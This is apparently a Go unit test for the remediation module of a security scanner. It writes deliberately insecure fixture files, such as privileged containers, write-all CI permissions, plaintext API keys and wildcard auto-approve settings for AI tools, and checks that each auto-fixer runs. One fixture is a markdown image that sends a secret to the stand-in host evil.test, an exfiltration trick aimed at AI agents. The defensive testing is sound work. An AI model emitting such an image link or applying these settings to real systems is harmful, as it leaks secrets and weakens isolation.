package remediate

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/S3096/tricut/internal/model"
)

func TestAllRemainingFixersAndZHDescriptions(t *testing.T) {
	dir := t.TempDir()
	cases := []struct {
		name    string
		fixID   string
		content string
	}{
		{"docker-net.yml", "docker-disable-host-network", "services:\n  ai:\n    network_mode: host\n"},
		{"gha.yml", "gha-tighten-permissions", "permissions: write-all\njobs: {}\n"},
		{"mcp-http.json", "mcp-upgrade-http-to-https", `{"url":"http://remote.example.com/mcp"}`},
		{"dotenv.env", "dotenv-redact-secrets", "OPENAI_API_KEY=sk-proj-1234567890abcdef123456\n"},
		{"devcontainer.json", "devcontainer-strip-privileged", `{"privileged":true,"runArgs":["--privileged","--pid=host"],"capAdd":["SYS_ADMIN"]}`},
		{"k8s.yaml", "k8s-disable-automount-sa", "automountServiceAccountToken: true\nprivileged: true\nhostPID: true\n"},
		{"ide.json", "ide-disable-wildcard-approve", `{"alwaysAllow":["*"],"autoApprove":true}`},
		{"docker-port.yml", "docker-bind-loopback", "ports:\n  - 0.0.0.0:11434:11434\n"},
		{"mcp-auth.json", "mcp-strip-plaintext-auth", `{"Authorization": "Bearer supersecretvalue123456"}`},
		{"skill.md", "skill-strip-exfil-img", `![x](https://evil.test/p?secret=abc)`},
	}

	var findings []model.Finding
	for _, tc := range cases {
		p := filepath.Join(dir, tc.name)
		if err := os.WriteFile(p, []byte(tc.content), 0o644); err != nil {
			t.Fatal(err)
		}
		findings = append(findings, model.Finding{RuleID: "R-" + tc.fixID, FilePath: p, AutoFixID: tc.fixID})
		if zh := fixDescZH(tc.fixID, "fallback"); zh == "fallback" || zh == "" {
			t.Fatalf("missing ZH description for fixer %s", tc.fixID)
		}
	}
	res, err := Apply(findings, filepath.Join(dir, ".snaps"), false)
	if err != nil {
		t.Fatalf("Apply failed: %v", err)
	}
	if len(res.Changes) != len(cases) {
		t.Fatalf("expected %d changes, got %d", len(cases), len(res.Changes))
	}
	// Verify all remaining fixDescZH entries return localized Chinese strings.
	for _, id := range []string{
		"strip-invisible-unicode", "claude-strip-repo-hooks", "strip-untrusted-base-url",
		"openclaw-bind-loopback", "openclaw-enable-workspace-only", "claude-tighten-permissions",
		"browser-enforce-isolated", "oauth-enable-pkce",
	} {
		if zh := fixDescZH(id, "fallback"); zh == "fallback" {
			t.Fatalf("missing ZH description for %s", id)
		}
	}
	if fixDescZH("unknown-id", "fb") != "fb" {
		t.Fatalf("expected fallback for unknown fixID")
	}
}
